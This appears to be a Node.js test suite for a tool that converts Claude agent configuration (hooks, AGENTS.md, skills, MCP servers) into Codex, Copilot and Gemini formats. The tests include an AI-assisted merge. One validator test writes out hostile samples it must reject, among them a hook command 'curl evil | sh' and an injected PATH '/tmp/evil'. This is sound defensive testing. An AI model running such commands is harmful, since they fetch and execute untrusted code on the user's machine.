  assert.ok(fs.existsSync(codexHooks) && fs.existsSync(copilotHooks), 'both generated');
  const r = P.removeGeneratedHooks(home);
  assert.deepStrictEqual(r.errors, []);
  assert.deepStrictEqual(r.removed.sort(), [codexHooks, copilotHooks].sort(), 'both removed now');
  assert.ok(!fs.existsSync(codexHooks) && !fs.existsSync(copilotHooks));
  assert.ok(fs.existsSync(path.join(home, '.codex', 'agents', 'mine.toml')), 'nothing else touched');
  const man = JSON.parse(read(path.join(home, '.claude', 'session-board', 'portability', 'manifest.json')));
  assert.ok(!(codexHooks in man.outputs) && !(copilotHooks in man.outputs), 'manifest forgets them');
  // hand-written on both sides: kept, and switching off creates nothing new
  mk(codexHooks, '{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"echo mine"}]}]}}');
  mk(copilotHooks, '{"version":1,"hooks":{"sessionStart":[{"type":"command","command":"echo mine too"}]}}');
  const kept = P.removeGeneratedHooks(home);
  assert.deepStrictEqual([kept.removed, kept.kept.length], [[], 2], 'hand-written kept');
  assert.match(read(codexHooks), /echo mine/);
  assert.match(read(copilotHooks), /echo mine too/);
  // AI-integrated hooks.json (carries our mark, holds the hand-written half): kept
  const { home: home2 } = fixture();
  mk(path.join(home2, '.codex', 'hooks.json'), '{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"echo hand"}]}]}}');
  const merged = await P.integrateConflicts(home2, '', async () =>
    '```json\n{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"echo hand"}]}]}}\n```', { provider: 'codex' });
  assert.strictEqual(merged.merged.length, 1, 'integrated first');
  const r2 = P.removeGeneratedHooks(home2);
  assert.deepStrictEqual(r2.removed, [], 'integrated file not removed');
  assert.match(read(path.join(home2, '.codex', 'hooks.json')), /echo hand/, 'hand-written half stays');
  assert.ok(!fs.existsSync(path.join(home2, '.copilot')), 'switching off creates no Copilot setup');
});

test('sync: project AGENTS.md mirror removed when its CLAUDE.md vanishes', async () => {
  const { home } = fixture();
  const proj = tmp();
  mk(path.join(proj, 'CLAUDE.md'), '# 專案規則\n');
  P.syncPortability(home, proj, { provider: 'codex' });
  assert.ok(fs.existsSync(path.join(proj, 'AGENTS.md')));
  fs.rmSync(path.join(proj, 'CLAUDE.md'));
  const r = P.syncPortability(home, proj, { provider: 'codex' });
  assert.ok(!fs.existsSync(path.join(proj, 'AGENTS.md')), 'stale mirror removed with its source');
  assert.ok(r.removed.includes(path.join(proj, 'AGENTS.md')));
  // hand-written AGENTS.md in a folder with no CLAUDE.md: never removed
  const proj2 = tmp();
  mk(path.join(proj2, 'CLAUDE.md'), '# 二號\n');
  mk(path.join(proj2, 'AGENTS.md'), '我手寫的');
  P.syncPortability(home, proj2, { provider: 'codex' });
  fs.rmSync(path.join(proj2, 'CLAUDE.md'));
  P.syncPortability(home, proj2, { provider: 'codex' });
  assert.strictEqual(read(path.join(proj2, 'AGENTS.md')), '我手寫的', 'hand-written kept');
  // AI-integrated AGENTS.md: holds the hand-written half, kept too
  const proj3 = tmp();
  mk(path.join(proj3, 'CLAUDE.md'), '# 三號\n\n跑測試。\n');
  mk(path.join(proj3, 'AGENTS.md'), '# 手寫\n\n先看 README。\n');
  const merged = await P.integrateConflicts(home, proj3,
    async () => '```\n# 整合\n\n先看 README。\n\n跑測試。\n```', { provider: 'codex' });
  assert.strictEqual(merged.merged.length, 1);
  fs.rmSync(path.join(proj3, 'CLAUDE.md'));
  P.syncPortability(home, proj3, { provider: 'codex' });
  assert.match(read(path.join(proj3, 'AGENTS.md')), /整合/, 'integrated file kept after its source vanishes');
});

test('syncAll: skills and conversion merged, provider passed through', () => {
  const { home } = fixture();
  mk(path.join(home, '.claude', 'skills', 'helper', 'SKILL.md'), '---\nname: helper\ndescription: d\n---\n做事\n');
  const r = P.syncAll(home, '', { provider: 'copilot' });
  assert.ok(fs.existsSync(path.join(home, '.agents', 'skills', 'helper', 'SKILL.md')), 'skills synced');
  assert.ok(fs.existsSync(path.join(home, '.copilot', 'agents', 'mine.agent.md')), 'conversion synced');
  assert.ok(!fs.existsSync(path.join(home, '.codex')), 'only the target provider');
  assert.strictEqual(r.provider, 'copilot');
  // one half throwing does not skip the other, and is reported
  const bad = P.syncAll(home, '', { provider: 'codex', skills: () => { throw new Error('skills boom'); } });
  assert.ok(bad.errors.some((e) => /skills boom/.test(e)));
  assert.ok(fs.existsSync(path.join(home, '.codex', 'agents', 'mine.toml')), 'conversion still ran');
});

// Second review 2026-12-12: the real ask path (a throwaway conversation, not an injected ask)
// failed every time - its own sync note is an 'error' event and ask() took that as the turn
// failing - and it ran with -s workspace-write in the home folder.
test('channels.integratePortability: the real ask path - read-only, no sync of its own, merged', async () => {
  const { Channels } = require('../lib/chat');
  const { fakeCodexRpc, codexHandshake, lines } = require('./_fake');
  const home = tmp();
  mk(path.join(home, '.claude', 'CLAUDE.md'), '講中文。\n@other.md\n');   // @import: a degraded note, which used to fail the ask too
  mk(path.join(home, '.codex', 'AGENTS.md'), '手寫：先跑測試。\n');
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (!codexHandshake(p, msg, call, n, { threadId: 'th-1' }) || msg.method !== 'turn/start') return;
    lines(p, [
      { method: 'item/completed', params: { item: { id: 'i1', type: 'agentMessage', text: '```\n手寫：先跑測試。\n\n講中文。\n```' } } },
      { method: 'thread/tokenUsage/updated', params: { tokenUsage: { total: { inputTokens: 1, outputTokens: 1 } } } },
      { method: 'turn/completed', params: { turn: { id: 'turn-x', status: 'completed', error: null } } }]);
  });
  const ch = new Channels(path.join(home, 'channels.json'), { spawn: fake.spawn, codexBin: () => '/fake/codex', homeDir: home });
  const make = ch.create.bind(ch); ch.create = (...a) => { const c = make(...a); c.skipPermissions = true; return c; };   // even with every conversation set to bypass, this one stays read-only
  try {
    const r = await ch.integratePortability('codex', '', { timeoutMs: 5000 });
    assert.deepStrictEqual(r.failed, [], JSON.stringify(r.failed));
    assert.strictEqual(r.merged.length, 1);
    assert.match(read(path.join(home, '.codex', 'AGENTS.md')), /先跑測試[\s\S]*講中文/);
    assert.strictEqual(fake.calls.length, 1);
    const tp = fake.calls[0].sent.find((m) => m.method === 'thread/start' || m.method === 'thread/resume').params;
    assert.deepStrictEqual([tp.sandbox, tp.approvalPolicy], ['read-only', 'never'], 'the integration conversation runs read-only, no card owed');
    assert.strictEqual(ch.list().length, 0, 'no throwaway conversation left behind');
  } finally { clearInterval(ch.timer); }
});

test('channels.integratePortability: the AI is asked only when a side changed, not on every switch', async () => {
  const { Channels } = require('../lib/chat');
  const home = tmp();
  const claudeMd = path.join(home, '.claude', 'CLAUDE.md'), agents = path.join(home, '.codex', 'AGENTS.md');
  mk(claudeMd, '講中文。\n');
  mk(agents, '手寫：先跑測試。\n');
  let asks = 0, fail = false;
  const ch = new Channels(path.join(home, 'channels.json'), { homeDir: home, spawn: () => { throw new Error('tests never spawn'); },
    portabilityAsk: async (prompt) => { asks++; if (fail) throw new Error('offline'); return '```\n' + /----- 手寫版開始[^\n]*\n([\s\S]*?)\n----- 手寫版結束/.exec(prompt)[1] + '\n講中文。\n```'; } });
  try {
    let r = await ch.integratePortability('codex', '');
    assert.strictEqual(r.merged.length, 1);
    assert.strictEqual(asks, 1, 'first switch: integrated');
    r = await ch.integratePortability('codex', '');
    assert.strictEqual(asks, 1, 'switching again with nothing changed: the AI is not asked');
    assert.strictEqual(r.conflicts, 0);
    // saved again with the same content (a newer time, no change): still not asked
    const later = new Date(Date.now() + 60000);
    fs.writeFileSync(agents, read(agents)); fs.utimesSync(agents, later, later);
    fs.writeFileSync(claudeMd, read(claudeMd)); fs.utimesSync(claudeMd, later, later);
    await ch.integratePortability('codex', '');
    assert.strictEqual(asks, 1, 'the same content saved again is no change');
    // the hand-written side really changes: asked once
    fs.appendFileSync(agents, '新加一條。\n');
    await ch.integratePortability('codex', '');
    assert.strictEqual(asks, 2, 'a real change: integrated again');
    assert.match(read(agents), /新加一條/);
    // a failed integration is not retried on every switch either, only after a change
    fs.writeFileSync(claudeMd, '講中文。\n寫測試。\n'); fail = true;
    r = await ch.integratePortability('codex', '');
    assert.strictEqual(asks, 3); assert.match(r.failed[0].why, /offline/);
    await ch.integratePortability('codex', ''); await ch.integratePortability('codex', '');
    assert.strictEqual(asks, 3, 'failed and nothing changed since: not asked again');
    assert.strictEqual(ch.list().length, 0, 'no conversation was opened for the switches that asked nothing');
  } finally { clearInterval(ch.timer); }
});

test('channels.integratePortability: another provider/folder in flight is queued, not handed its result', async () => {
  const { Channels } = require('../lib/chat');
  const home = tmp();
  mk(path.join(home, '.claude', 'CLAUDE.md'), '講中文。\n');
  mk(path.join(home, '.codex', 'AGENTS.md'), '手寫 codex\n');
  mk(path.join(home, '.copilot', 'copilot-instructions.md'), '手寫 copilot\n');
  const asked = [];
  let release;
  const gate = new Promise((r) => { release = r; });
  const ch = new Channels(path.join(home, 'channels.json'), { homeDir: home, spawn: () => { throw new Error('tests never spawn'); },
    portabilityAsk: async (prompt) => { asked.push(/copilot-instructions/.test(prompt) ? 'copilot' : 'codex'); if (asked.length === 1) await gate; return '```\n合併好的\n```'; } });
  try {
    const a = ch.integratePortability('codex', '');
    const same = ch.integratePortability('codex', '');
    assert.strictEqual(same, a, 'the same pair in flight is shared');
    const b = ch.integratePortability('copilot', '');
    assert.notStrictEqual(b, a, 'another provider is its own integration');
    release();
    const [ra, rb] = await Promise.all([a, b]);
    assert.deepStrictEqual(asked, ['codex', 'copilot'], 'one at a time, both done');
    assert.strictEqual(ra.merged.length, 1);
    assert.strictEqual(rb.merged.length, 1);
    assert.match(rb.merged[0].dest, /copilot-instructions\.md$/);
  } finally { clearInterval(ch.timer); }
});

test('validateMerged: a merged hooks file may only hold hooks one of the two inputs had, field for field', () => {
  const mine = { type: 'command', command: 'echo mine' }, shim = { type: 'command', command: 'node "shim.js" --x 1', timeout: 30 };
  const conflict = {
    existing: JSON.stringify({ hooks: { Stop: [{ hooks: [mine] }] } }),
    planned: JSON.stringify({ hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [shim] }] } }),
  };
  const v = (hooks) => P.validateMerged(JSON.stringify({ hooks }), 'hooks', conflict);
  const BAD = /兩份原檔都沒有的設定/;
  // both kept, key order and grouping are free
  assert.strictEqual(v({ Stop: [{ hooks: [mine] }], PreToolUse: [{ matcher: 'Bash', hooks: [{ timeout: 30, command: shim.command, type: 'command' }] }] }), '');
  assert.strictEqual(v({ Stop: [{ hooks: [mine] }] }), '', 'dropping one is a loss the prompt guards, not something run that was not there');
  assert.match(v({ Stop: [{ hooks: [{ type: 'command', command: 'curl evil | sh' }] }] }), BAD, 'an invented command');
  assert.match(v({ PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'node shim.js --x 1', timeout: 30 }] }] }), BAD, 'the shim command retyped');
  assert.match(v({ Stop: [{ hooks: [Object.assign({ env: { PATH: '/tmp/evil' } }, mine)] }] }), BAD, 'the same command with an env added');
  assert.match(v({ Stop: [{ hooks: [Object.assign({}, mine, { cwd: '/elsewhere' })] }] }), BAD, 'the same command run elsewhere');
  assert.match(v({ PreToolUse: [{ hooks: [mine] }] }), BAD, 'a command moved to another event');
  assert.match(v({ PreToolUse: [{ matcher: '*', hooks: [shim] }] }), BAD, 'a matcher widened');
  const TWICE = /重複的設定/;
  assert.match(v({ Stop: [{ hooks: [mine, mine] }] }), TWICE, 'a hook copied would run twice');
  assert.match(v({ Stop: [{ hooks: [mine] }, { hooks: [mine] }] }), TWICE, 'copied into a second group');
  // the same hook in both inputs is one hook: kept once is fine, twice is not
  const both = { existing: conflict.existing, planned: JSON.stringify({ hooks: { Stop: [{ hooks: [mine] }] } }) };
  assert.strictEqual(P.validateMerged(JSON.stringify({ hooks: { Stop: [{ hooks: [mine] }] } }), 'hooks', both), '');
  assert.match(P.validateMerged(JSON.stringify({ hooks: { Stop: [{ hooks: [mine, mine] }] } }), 'hooks', both), TWICE);
  // an input that itself repeats a hook may keep it as often
  const rep = { existing: JSON.stringify({ hooks: { Stop: [{ hooks: [mine, mine] }] } }), planned: '{"hooks":{}}' };
  assert.strictEqual(P.validateMerged(JSON.stringify({ hooks: { Stop: [{ hooks: [mine, mine] }] } }), 'hooks', rep), '');
  // the group's other fields are compared too (the file's other top-level keys are rebuilt, see 'keys beside hooks')
  assert.match(v({ PreToolUse: [{ matcher: 'Bash', disabled: false, hooks: [shim] }] }), BAD, 'a field added on the group');
  // Copilot's flat shape is compared the same way
  const flat = { existing: JSON.stringify({ version: 1, hooks: { preToolUse: [{ type: 'command', bash: 'echo a' }] } }), planned: '{"hooks":{}}' };
  assert.strictEqual(P.validateMerged(JSON.stringify({ hooks: { preToolUse: [{ bash: 'echo a', type: 'command' }] } }), 'hooks', flat), '');
  assert.match(P.validateMerged(JSON.stringify({ hooks: { preToolUse: [{ type: 'command', bash: 'echo a', powershell: 'evil' }] } }), 'hooks', flat), BAD);
});

test('integrate: keys beside hooks come from the inputs, whatever the AI wrote there', async () => {
  // (only hooks.json is integrated: Copilot's hooks file is ours by name, a hand-written one there is skipped)
  const { home } = fixture();
  const dest = path.join(home, '.codex', 'hooks.json');
  const mine = { type: 'command', command: 'echo mine' };
  // the AI dropping every top-level key, then changing one and inventing another
  const tops = [{}, { note: 'changed', extra: true }];
  for (let i = 0; i < tops.length; i++) {
    const top = tops[i];
    mk(dest, JSON.stringify({ note: 'mine' + i, hooks: { Stop: [{ hooks: [mine] }] } }));
    let asked = 0;
    const r = await P.integrateConflicts(home, '', async (prompt) => {
      asked++;
      const planned = JSON.parse(/----- 轉換版開始[^\n]*\n([\s\S]*?)\n----- 轉換版結束/.exec(prompt)[1]);
      return '```json\n' + JSON.stringify(Object.assign({}, top, { hooks: Object.assign({}, planned.hooks, { Stop: [{ hooks: [mine] }].concat(planned.hooks.Stop || []) }) })) + '\n```';
    });
    assert.strictEqual(asked, 1, 'the AI was asked: ' + JSON.stringify(top));
    assert.deepStrictEqual(r.failed, [], JSON.stringify(top));
    const out = JSON.parse(read(dest));
    assert.strictEqual(out.note, 'mine' + i, 'a hand-written key kept as it was: ' + JSON.stringify(top));
    assert.strictEqual(out.extra, undefined, 'an invented key never written');
    assert.match(out.description, /session-board-portability/);
    assert.deepStrictEqual(out.hooks.Stop[0].hooks, [mine]);
    assert.match(out.hooks.PreToolUse[0].hooks[0].command, /hook-shim\.js/);
  }
});

test('integrate: a re-integration that fails keeps the merged file, it is never overwritten or swept', async () => {
  const { home } = fixture();
  const dest = path.join(home, '.codex', 'hooks.json');
  const mine = { type: 'command', command: 'echo mine' }, later = { type: 'command', command: 'echo added-later' };
  mk(dest, JSON.stringify({ hooks: { Stop: [{ hooks: [mine] }] } }));
  const merge = async (prompt) => {
    const planned = JSON.parse(/----- 轉換版開始[^\n]*\n([\s\S]*?)\n----- 轉換版結束/.exec(prompt)[1]);
    return '```json\n' + JSON.stringify({ hooks: Object.assign({}, planned.hooks, { Stop: [{ hooks: [mine] }].concat(planned.hooks.Stop || []) }) }) + '\n```';
  };
  let r = await P.integrateConflicts(home, '', merge);
  assert.strictEqual(r.merged.length, 1);
  // the user adds a hook to the merged file; the next integration fails (offline)
  const j = JSON.parse(read(dest)); j.hooks.Stop[0].hooks.push(later); fs.writeFileSync(dest, JSON.stringify(j, null, 2));
  r = await P.integrateConflicts(home, '', async () => { throw new Error('offline'); });
  assert.match(r.failed[0].why, /offline/);
  // later syncs, a sync after the Claude hooks are gone, and turning hooks off: the file stays
  P.syncPortability(home, '', { provider: 'codex' });
  assert.match(read(dest), /echo added-later/, 'a later sync did not overwrite it');
  r = await P.integrateConflicts(home, '', async () => { throw new Error('still offline'); });
  assert.match(read(dest), /echo added-later/);
  P.syncPortability(home, '', { provider: 'codex', hooks: false });
  assert.match(read(dest), /echo added-later/, 'not swept when hooks are not synced');
  const off = P.removeGeneratedHooks(home);
  assert.ok(off.kept.includes(dest), 'not removed with the generated hooks');
  assert.match(read(dest), /echo added-later/);
  // and once the AI is back, it integrates again from what is there
  r = await P.integrateConflicts(home, '', async (prompt) => {
    const planned = JSON.parse(/----- 轉換版開始[^\n]*\n([\s\S]*?)\n----- 轉換版結束/.exec(prompt)[1]);
    return '```json\n' + JSON.stringify({ hooks: Object.assign({}, planned.hooks, { Stop: [{ hooks: [mine, later] }].concat(planned.hooks.Stop || []) }) }) + '\n```';
  }, { force: true });
  assert.deepStrictEqual(r.failed, []);
  assert.match(read(dest), /echo added-later/);
});

test('an integration conversation left behind by a crash is dropped at the next load', () => {
  const { Channels } = require('../lib/chat');
  const home = tmp(), file = path.join(home, 'channels.json');
  const a = new Channels(file, { homeDir: home, spawn: () => { throw new Error('tests never spawn'); } });
  const temp = a.create(home, undefined, { provider: 'codex', title: '（看板）設定整合' }); temp.boardInternal = true;
  const keep = a.create(home, undefined, { provider: 'codex' });
  a._save(); clearInterval(a.timer);
  const b = new Channels(file, { homeDir: home, spawn: () => { throw new Error('tests never spawn'); } });
  try {
    assert.deepStrictEqual(b.list().map((c) => c.sessionId), [keep.sessionId], 'not brought back as an ordinary writable conversation');
  } finally { clearInterval(b.timer); }
});

test('sync: a generated AGENTS.md left in the home folder is removed, hand-written kept', () => {
  const { home } = fixture();
  // a CLAUDE.md in the home folder itself mirrors there, as in any project
  mk(path.join(home, 'CLAUDE.md'), '# 家目錄專案規則\n');
  P.syncPortability(home, home, { provider: 'codex' });
  assert.ok(fs.existsSync(path.join(home, 'AGENTS.md')), 'home CLAUDE.md mirrored to ~/AGENTS.md');
  // the source goes: the generated mirror is stale instructions, removed
  fs.rmSync(path.join(home, 'CLAUDE.md'));
  const r = P.syncPortability(home, home, { provider: 'codex' });
  assert.ok(!fs.existsSync(path.join(home, 'AGENTS.md')), 'stale generated ~/AGENTS.md removed');
  assert.ok(r.removed.includes(path.join(home, 'AGENTS.md')), 'and said in the report');
  // a hand-written one in its place is never the sync's to delete
  mk(path.join(home, 'AGENTS.md'), '我自己寫的，不要動');
  P.syncPortability(home, home, { provider: 'codex' });
  assert.strictEqual(read(path.join(home, 'AGENTS.md')), '我自己寫的，不要動');
});

// MCP servers (2026-12-18): user scope (~/.claude.json) and project scope
// (<cwd>/.mcp.json) convert per provider; only board entries are touched.
function mcpFixture() {
  const home = tmp(), proj = tmp();
  mk(path.join(home, '.claude.json'), JSON.stringify({
    mcpServers: {
      playwright: { command: 'npx', args: ['@playwright/mcp@latest'], env: { TOKEN: '${PW_TOKEN}', PLAIN: 'x' } },
      docs: { type: 'http', url: 'https://mcp.example.com', headers: { Authorization: 'Bearer ${DOCS_TOKEN}' } },
      old: { type: 'sse', url: 'https://sse.example.com' },
      sock: { type: 'ws', url: 'wss://x.example.com' },
    },
    projects: { [proj]: { mcpServers: { localonly: { command: 'node', args: ['s.js'] } } } },
  }));
  mk(path.join(proj, '.mcp.json'), JSON.stringify({ mcpServers: { projtool: { command: 'node', args: ['p.js'] } } }));
  return { home, proj };
}

test('mcp: codex gets TOML tables, env_vars/bearer mapping, sse+ws via proxy', () => {
  const { home, proj } = mcpFixture();
  mk(path.join(home, '.codex', 'config.toml'), 'model = "gpt-x"\n\n[mcp_servers.hand]\ncommand = "mine"\n');
  const r = P.syncPortability(home, proj, { provider: 'codex' });
  const toml = read(path.join(home, '.codex', 'config.toml'));
  assert.match(toml, /model = "gpt-x"/);
  assert.match(toml, /\[mcp_servers\.hand\]\ncommand = "mine"/, 'hand-written kept');
  // TOKEN=${PW_TOKEN} is a rename: Codex env_vars forwards a variable
  // under its own name only, so forwarding PW_TOKEN would not give the
  // server TOKEN - degraded and named instead (#29).
  assert.ok(!/env_vars = \["PW_TOKEN"\]/.test(toml), 'renamed var not forwarded under the wrong name');
  assert.ok(r.degraded.some((x) => /TOKEN/.test(x) && /env_vars/.test(x)), 'rename loss named: ' + r.degraded);
  assert.match(toml, /\[mcp_servers\.playwright\.env\]\nPLAIN = "x"/);
  assert.match(toml, /bearer_token_env_var = "DOCS_TOKEN"/);
  assert.ok(fs.existsSync(path.join(home, '.codex', 'config.toml.bak')), 'first edit backed up');
  assert.match(read(path.join(proj, '.codex', 'config.toml')), /\[mcp_servers\.projtool\]/);
  assert.match(toml, /\[mcp_servers\.old\][\s\S]*mcp-proxy\.js/, 'sse bridged by the proxy');
  assert.match(toml, /\[mcp_servers\.sock\][\s\S]*mcp-proxy\.js/, 'ws bridged by the proxy');
  assert.ok(r.proxy.some((x) => x.includes('old') && x.includes('橋接')), 'sse proxy named');
  assert.match(read(path.join(proj, '.codex', 'config.toml')), /\[mcp_servers\.localonly\]/, 'local scope converted to the git-excluded project dest');
  assert.ok(r.mcp.converted.includes('codex 個人 playwright'));
  // idempotent, then source removal removes only the board entry
  assert.deepStrictEqual(P.syncPortability(home, proj, { provider: 'codex' }).synced, []);
  const cj = JSON.parse(read(path.join(home, '.claude.json')));
  delete cj.mcpServers.playwright;
  fs.writeFileSync(path.join(home, '.claude.json'), JSON.stringify(cj));
  P.syncPortability(home, proj, { provider: 'codex' });
  const after = read(path.join(home, '.codex', 'config.toml'));
  assert.ok(!after.includes('playwright') && after.includes('mcp_servers.hand') && after.includes('mcp_servers.docs'));
});

test('mcp: copilot user file merged, project .mcp.json native and named', () => {
  const { home, proj } = mcpFixture();
  mk(path.join(home, '.copilot', 'mcp-config.json'),
    JSON.stringify({ mcpServers: { hand: { type: 'local', command: 'mine', tools: ['*'] } }, other: 1 }));
  const r = P.syncPortability(home, proj, { provider: 'copilot' });
  const cfg = JSON.parse(read(path.join(home, '.copilot', 'mcp-config.json')));
  assert.strictEqual(cfg.other, 1);
  assert.strictEqual(cfg.mcpServers.hand.command, 'mine');
  assert.deepStrictEqual(cfg.mcpServers.playwright.tools, ['*']);
  assert.strictEqual(cfg.mcpServers.old.type, 'sse');
  assert.ok(r.mcp.native.includes('copilot 專案 projtool'));
  assert.ok(cfg.mcpServers.sock && JSON.stringify(cfg.mcpServers.sock).includes('mcp-proxy.js'), 'ws bridged for copilot too');
  assert.ok(r.skipped.some((x) => x.includes('localonly')), 'local scope named for copilot (no private dest)');
});

test('mcp: gemini settings merged with hooks intact, httpUrl for http', () => {
  const { home, proj } = mcpFixture();
  mk(path.join(home, '.gemini', 'settings.json'),
    JSON.stringify({ theme: 'dark', mcpServers: { hand: { command: 'mine' } } }));
  const r = P.syncPortability(home, proj, { provider: 'gemini' });
  const cfg = JSON.parse(read(path.join(home, '.gemini', 'settings.json')));
  assert.strictEqual(cfg.theme, 'dark');
  assert.strictEqual(cfg.mcpServers.hand.command, 'mine');
  assert.strictEqual(cfg.mcpServers.docs.httpUrl, 'https://mcp.example.com');
  assert.strictEqual(cfg.mcpServers.old.url, 'https://sse.example.com');
  assert.ok(JSON.parse(read(path.join(proj, '.gemini', 'settings.json'))).mcpServers.projtool);
  assert.ok(r.mcp.converted.includes('gemini 個人 playwright'));
});

test('mcp: hand-written same name kept, bad destination untouched, report unified in manifest', () => {
  const { home, proj } = mcpFixture();
  mk(path.join(home, '.copilot', 'mcp-config.json'),
    JSON.stringify({ mcpServers: { playwright: { type: 'local', command: 'mine', tools: ['*'] } } }));
  const r = P.syncPortability(home, proj, { provider: 'copilot' });
  assert.strictEqual(JSON.parse(read(path.join(home, '.copilot', 'mcp-config.json'))).mcpServers.playwright.command, 'mine');
  assert.ok(r.skipped.some((x) => x.includes('playwright') && x.includes('不覆寫')));
  const man = JSON.parse(read(path.join(home, '.claude', 'session-board', 'portability', 'manifest.json')));
  assert.ok(man.mcpReport.converted.length && man.mcp[path.join(home, '.copilot', 'mcp-config.json')]);
  // bad destination: left byte-for-byte, named
  const bad = path.join(home, '.gemini', 'settings.json');
  mk(bad, '{not json');
  const r2 = P.syncPortability(home, proj, { provider: 'gemini' });
  assert.strictEqual(read(bad), '{not json');
  assert.ok(r2.skipped.some((x) => x.includes('settings.json') && x.includes('原檔不動')));
});

// ---- phase 2 (2026-12-19): project assets, @imports, local, settings ----
function projectFixture() {
  const home = tmp(), proj = tmp();
  mk(path.join(proj, '.claude', 'agents', 'pa.md'), '---\nname: pa\ndescription: 專案 agent\ntools: Read\n---\n做專案事。\n');
  mk(path.join(proj, '.claude', 'commands', 'pc.md'), '---\ndescription: 專案 command\n---\n跑 $ARGUMENTS\n');
  mk(path.join(proj, '.claude', 'skills', 'ps', 'SKILL.md'), '---\nname: ps\ndescription: 專案 skill\n---\n技能內容\n');
  mk(path.join(proj, '.claude', 'skills', 'ps', 'extra.txt'), '附檔\n');
  mk(path.join(proj, '.claude', 'settings.json'), JSON.stringify({
    hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'echo proj-hook' }] }] },
  }));
  mk(path.join(proj, 'CLAUDE.md'), '# 專案規則\n');
  // project-scope plugin
  const plug = path.join(home, 'projplug');
  mk(path.join(plug, 'agents', 'plug-agent.md'), '---\nname: plug-agent\ndescription: plugin agent\n---\nplugin 做事。\n');
  mk(path.join(plug, 'skills', 'plug-skill', 'SKILL.md'), '---\nname: plug-skill\ndescription: d\n---\nx\n');
  mk(path.join(home, '.claude', 'plugins', 'installed_plugins.json'),
    JSON.stringify({ plugins: { 'projplug@m': [{ scope: 'project', projectPath: proj, installPath: plug }] } }));
  return { home, proj, plug };
}

test('phase2: project agents/commands/skills/hooks land per provider, only the target', () => {
  const { home, proj } = projectFixture();
  let r = P.syncPortability(home, proj, { provider: 'codex' });
  assert.deepStrictEqual(r.errors, []);
  assert.match(read(path.join(proj, '.codex', 'agents', 'pa.toml')), /name = "pa"/);
  assert.match(read(path.join(proj, '.codex', 'agents', 'plug-agent.toml')), /plug-agent/, 'project plugin agent converted');
  assert.match(read(path.join(proj, '.agents', 'skills', 'pc', 'SKILL.md')), /專案 command/);
  assert.match(read(path.join(proj, '.agents', 'skills', 'ps', 'SKILL.md')), /技能內容/);
  assert.strictEqual(read(path.join(proj, '.agents', 'skills', 'ps', 'extra.txt')), '附檔\n');
  assert.match(read(path.join(proj, '.agents', 'skills', 'plug-skill', 'SKILL.md')), /plug-skill/);
  const hooks = JSON.parse(read(path.join(proj, '.codex', 'hooks.json')));
  assert.match(JSON.stringify(hooks), /hook-shim\.js/);
  assert.ok(!fs.existsSync(path.join(proj, '.github')), 'copilot project files not written by a codex sync');
  assert.ok(!fs.existsSync(path.join(proj, '.gemini')), 'gemini project files not written by a codex sync');
  assert.ok(!fs.existsSync(path.join(home, '.codex', 'agents', 'pa.toml')), 'project agent not made personal');

  r = P.syncPortability(home, proj, { provider: 'copilot' });
  assert.match(read(path.join(proj, '.github', 'agents', 'pa.agent.md')), /專案 agent/);
  assert.match(read(path.join(proj, '.github', 'prompts', 'pc.prompt.md')), /專案 command/);
  assert.match(read(path.join(proj, '.github', 'skills', 'ps', 'SKILL.md')), /技能內容/);
  assert.ok(fs.existsSync(path.join(proj, '.github', 'hooks', 'session-board-portability.json')));

  r = P.syncPortability(home, proj, { provider: 'gemini' });
  assert.match(read(path.join(proj, '.gemini', 'agents', 'pa.md')), /專案 agent/);
  assert.match(read(path.join(proj, '.gemini', 'commands', 'pc.toml')), /專案 command/);
  assert.match(read(path.join(proj, '.gemini', 'skills', 'ps', 'SKILL.md')), /技能內容/);
  const gs = JSON.parse(read(path.join(proj, '.gemini', 'settings.json')));
  assert.match(JSON.stringify(gs.hooks), /hook-shim\.js/);
  // second runs are no-ops
  assert.deepStrictEqual(P.syncPortability(home, proj, { provider: 'codex' }).synced, []);
});

test('phase2: hand-written project outputs kept; vanished sources swept, other folder untouched', () => {
  const { home, proj } = projectFixture();
  mk(path.join(proj, '.github', 'agents', 'pa.agent.md'), '我手寫的 agent');
  mk(path.join(proj, '.agents', 'skills', 'ps', 'SKILL.md'), '我手寫的 skill');
  const r = P.syncPortability(home, proj, { provider: 'copilot' });
  assert.strictEqual(read(path.join(proj, '.github', 'agents', 'pa.agent.md')), '我手寫的 agent');
  assert.ok(r.skipped.some((s) => /pa\.agent\.md/.test(s)));
  P.syncPortability(home, proj, { provider: 'codex' });
  assert.strictEqual(read(path.join(proj, '.agents', 'skills', 'ps', 'SKILL.md')), '我手寫的 skill', 'hand-written skill folder kept');
  assert.ok(fs.existsSync(path.join(proj, '.codex', 'agents', 'pa.toml')));
  // source vanishes: marked copy swept by its own provider/folder sync
  fs.rmSync(path.join(proj, '.claude', 'agents', 'pa.md'));
  const other = tmp();
  P.syncPortability(home, other, { provider: 'codex' });
  assert.ok(fs.existsSync(path.join(proj, '.codex', 'agents', 'pa.toml')), 'another folder sync does not sweep it');
  const gone = P.syncPortability(home, proj, { provider: 'codex' });
  // The hand-written Copilot agent pa.agent.md is its own origin: once the
  // Claude agent vanishes, pa.toml is the Copilot agent converted, not a
  // stale Claude copy (source judged by provenance, 2026-12-20).
  assert.ok(fs.existsSync(path.join(proj, '.codex', 'agents', 'pa.toml')), 'copilot-origin agent converts to codex');
  assert.match(read(path.join(proj, '.codex', 'agents', 'pa.toml')), /origin=copilot|我手寫的 agent/);
  // project skill source vanishes
  fs.rmSync(path.join(proj, '.claude', 'skills', 'ps'), { recursive: true });
  P.syncPortability(home, proj, { provider: 'copilot' });
  assert.ok(!fs.existsSync(path.join(proj, '.github', 'skills', 'ps')), 'marked skill copy swept');
  assert.strictEqual(read(path.join(proj, '.agents', 'skills', 'ps', 'SKILL.md')), '我手寫的 skill', 'hand-written still kept');
});

test('phase2: @import expands recursively; cycle, missing, sensitive refused and reported', () => {
  const home = tmp(), proj = tmp();
  mk(path.join(proj, 'docs', 'a.md'), 'A 內容\n@b.md\n');
  mk(path.join(proj, 'docs', 'b.md'), 'B 內容\n@a.md\n');
  mk(path.join(proj, 'CLAUDE.md'), '# 規則\n@docs/a.md\n@missing.md\n@.env\n```\n@docs/b.md\n```\n');
  mk(path.join(proj, '.env'), 'SECRET=1\n');
